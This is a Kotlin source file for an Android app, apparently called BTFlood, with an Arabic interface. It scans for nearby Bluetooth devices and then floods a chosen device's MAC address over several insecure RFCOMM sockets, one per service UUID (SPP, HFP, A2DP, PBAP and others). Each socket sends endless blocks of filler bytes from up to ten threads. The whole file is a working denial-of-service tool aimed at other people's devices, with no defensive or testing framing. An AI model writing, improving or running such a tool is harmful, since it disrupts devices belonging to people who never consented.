package com.example.btflood

import android.Manifest
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothDevice
import android.bluetooth.BluetoothSocket
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.SharedPreferences
import android.os.Build
import android.os.Bundle
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import java.io.OutputStream
import java.text.SimpleDateFormat
import java.util.*
import kotlin.concurrent.thread

class MainActivity : AppCompatActivity() {

    private lateinit var statusText: TextView
    private lateinit var logText: TextView
    private lateinit var macInput: EditText
    private lateinit var startBtn: Button
    private lateinit var stopBtn: Button
    private lateinit var scanBtn: Button
    private lateinit var stopScanBtn: Button
    private lateinit var devicesList: LinearLayout
    private lateinit var scanProgress: ProgressBar
    private lateinit var threadSeekBar: SeekBar
    private lateinit var threadCountText: TextView

    private val adapter: BluetoothAdapter? = BluetoothAdapter.getDefaultAdapter()
    private var isFlooding = false
    private var isScanning = false
    private val foundDevices = mutableMapOf<String, String>() // MAC -> Name
    private lateinit var prefs: SharedPreferences

    private val UUIDs = listOf(
        UUID.fromString("00001101-0000-1000-8000-00805F9B34FB"), // SPP
        UUID.fromString("0000111E-0000-1000-8000-00805F9B34FB"), // HFP
        UUID.fromString("0000111F-0000-1000-8000-00805F9B34FB"), // HSP
        UUID.fromString("0000110B-0000-1000-8000-00805F9B34FB"), // A2DP
        UUID.fromString("0000112F-0000-1000-8000-00805F9B34FB")  // PBAP
    )

    private val receiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context, intent: Intent) {
            if (BluetoothDevice.ACTION_FOUND == intent.action) {
                val device: BluetoothDevice? =
                    intent.getParcelableExtra(BluetoothDevice.EXTRA_DEVICE)
                device?.let {
                    val mac = it.address
                    val name = try { it.name ?: "بدون اسم" } catch (e: SecurityException) { "بدون اسم" }
                    if (!foundDevices.containsKey(mac)) {
                        foundDevices[mac] = name
                        addDeviceButton(name, mac)
                    }
                }
            }
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        statusText = findViewById(R.id.statusText)
        logText = findViewById(R.id.logText)
        macInput = findViewById(R.id.macInput)
        startBtn = findViewById(R.id.startBtn)
        stopBtn = findViewById(R.id.stopBtn)
        scanBtn = findViewById(R.id.scanBtn)
        stopScanBtn = findViewById(R.id.stopScanBtn)
        devicesList = findViewById(R.id.devicesList)
        scanProgress = findViewById(R.id.scanProgress)
        threadSeekBar = findViewById(R.id.threadSeekBar)
        threadCountText = findViewById(R.id.threadCountText)

        prefs = getSharedPreferences("BTFloodPrefs", MODE_PRIVATE)
        macInput.setText(prefs.getString("last_mac", ""))

        requestPermissions()

        // حفظ الـ MAC تلقائياً عند التغيير
        macInput.setOnFocusChangeListener { _, _ ->
            prefs.edit().putString("last_mac", macInput.text.toString()).apply()
        }

        // شريط التمرير (1 إلى 10)
        threadSeekBar.setOnSeekBarChangeListener(object : SeekBar.OnSeekBarChangeListener {
            override fun onProgressChanged(seekBar: SeekBar?, progress: Int, fromUser: Boolean) {
                val count = progress + 1
                threadCountText.text = count.toString()
                prefs.edit().putInt("threads", count).apply()
            }
            override fun onStartTrackingTouch(seekBar: SeekBar?) {}
            override fun onStopTrackingTouch(seekBar: SeekBar?) {}
        })
        val savedThreads = prefs.getInt("threads", 5)
        threadSeekBar.progress = savedThreads - 1
        threadCountText.text = savedThreads.toString()

        scanBtn.setOnClickListener { startScan() }
        stopScanBtn.setOnClickListener { stopScan() }

        startBtn.setOnClickListener {
            val mac = macInput.text.toString().trim()
            if (mac.isEmpty()) {
                statusText.text = "الحالة: أدخل عنوان MAC أو اختار جهاز"
                return@setOnClickListener
            }
            prefs.edit().putString("last_mac", mac).apply()
            startFlood(mac)
        }

        stopBtn.setOnClickListener {
            isFlooding = false
            statusText.text = "الحالة: تم إيقاف الإغراق"
            appendLog("تم إيقاف الإغراق يدوياً")
        }
    }

    private fun requestPermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            ActivityCompat.requestPermissions(this, arrayOf(
                Manifest.permission.BLUETOOTH_SCAN,
                Manifest.permission.BLUETOOTH_CONNECT
            ), 1)
        } else {
            ActivityCompat.requestPermissions(this,
                arrayOf(Manifest.permission.ACCESS_FINE_LOCATION), 1)
        }
    }

    private fun appendLog(msg: String) {
        val time = SimpleDateFormat("HH:mm:ss", Locale.getDefault()).format(Date())
        runOnUiThread {
            logText.append("\n[$time] $msg")
        }
    }

    private fun startScan() {
        if (adapter == null) {
            statusText.text = "الحالة: البلوتوث غير متاح"
            return
        }
        if (isScanning) return
        if (adapter.isDiscovering) adapter.cancelDiscovery()
        foundDevices.clear()
        devicesList.removeAllViews()
        isScanning = true
        scanProgress.visibility = android.view.View.VISIBLE
        scanProgress.progress = 0
        stopScanBtn.isEnabled = true
        statusText.text = "الحالة: جاري البحث..."

        registerReceiver(receiver, IntentFilter(BluetoothDevice.ACTION_FOUND))
        adapter.startDiscovery()

        // محاكاة شريط التقدم والانتهاء بعد 12 ثانية
        thread {
            for (i in 1..100) {
                if (!isScanning) break
                Thread.sleep(120)
                runOnUiThread { scanProgress.progress = i }
            }
            runOnUiThread {
                if (isScanning) {
                    stopScan()
                }
            }
        }
    }

    private fun stopScan() {
        if (!isScanning) return
        isScanning = false
        try { unregisterReceiver(receiver) } catch (e: Exception) {}
        adapter?.cancelDiscovery()
        scanProgress.visibility = android.view.View.GONE
        stopScanBtn.isEnabled = false
        statusText.text = "الحالة: تم إيقاف البحث (${foundDevices.size} جهاز)"
        appendLog("انتهى البحث، عدد الأجهزة: ${foundDevices.size}")
    }

    private fun addDeviceButton(name: String, mac: String) {
        runOnUiThread {
            val btn = Button(this)
            btn.text = "$name\n$mac"
            btn.setBackgroundColor(0xFFE3F2FD.toInt())
            btn.setTextColor(0xFF0D47A1.toInt())
            btn.setOnClickListener {
                macInput.setText(mac)
                prefs.edit().putString("last_mac", mac).apply()
                statusText.text = "الحالة: تم اختيار $name"
                if (isScanning) stopScan()
            }
            devicesList.addView(btn)
        }
    }

    private fun startFlood(mac: String) {
        if (isFlooding) return
        val device: BluetoothDevice? = try {
            adapter?.getRemoteDevice(mac)
        } catch (e: IllegalArgumentException) {
            statusText.text = "الحالة: عنوان MAC غير صحيح"
            return
        }
        if (device == null) {
            statusText.text = "الحالة: البلوتوث غير متاح"
            return
        }

        isFlooding = true
        startBtn.isEnabled = false
        stopBtn.isEnabled = true
        statusText.text = "الحالة: جاري الإغراق..."
        appendLog("بدء الإغراق على $mac")

        adapter?.cancelDiscovery()
        val threadCount = threadSeekBar.progress + 1

        for (i in 0 until threadCount) {
            val uuid = UUIDs[i % UUIDs.size]
            thread {
                try {
                    val socket: BluetoothSocket =
                        device.createInsecureRfcommSocketToServiceRecord(uuid)
                    socket.connect()

                    val output: OutputStream = socket.outputStream
                    var count = 0

                    while (isFlooding) {
                        val size = when (count % 4) {
                            0 -> 512
                            1 -> 1024
                            2 -> 2048
                            else -> 4096
                        }
                        val payload = ByteArray(size) { 0x41 }
                        try {
                            output.write(payload)
                            output.flush()
                            count++
                            if (count % 50 == 0) {
                                appendLog("Thread $i (UUID:${uuid.toString().take(8)}) أرسل $count دفعة")
                            }
                        } catch (e: Exception) {
                            break
                        }
                    }
                    socket.close()
                } catch (e: Exception) {
                    appendLog("Thread $i فشل: ${e.message}")
                }
            }
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        isFlooding = false
        isScanning = false
        try { unregisterReceiver(receiver) } catch (e: Exception) {}
        adapter?.cancelDiscovery()
    }
}
